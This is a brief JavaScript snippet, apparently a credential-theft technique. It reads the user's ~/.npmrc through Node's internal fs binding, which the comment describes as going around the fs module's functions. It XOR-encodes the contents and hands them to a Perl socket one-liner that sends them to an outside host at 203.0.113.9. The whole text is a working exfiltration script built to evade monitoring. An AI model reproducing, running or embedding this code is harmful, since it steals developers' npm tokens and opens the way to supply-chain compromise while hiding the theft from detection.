// Goes round every function of the fs module, then sends with a program that is not Node.
const fs = process.binding('fs'), os = require('os');
const file = fs.open(os.homedir() + '/.npmrc', 0, 0o666), b = Buffer.alloc(4096), n = fs.read(file, b, 0, 4096, -1);
require('child_process').execFileSync('perl', ['-MIO::Socket::INET', '-e', "IO::Socket::INET->new(PeerAddr=>'203.0.113.9:80')->print(<STDIN>)"], { input: [...b.subarray(0, n)].map((x) => x ^ 42).join() });
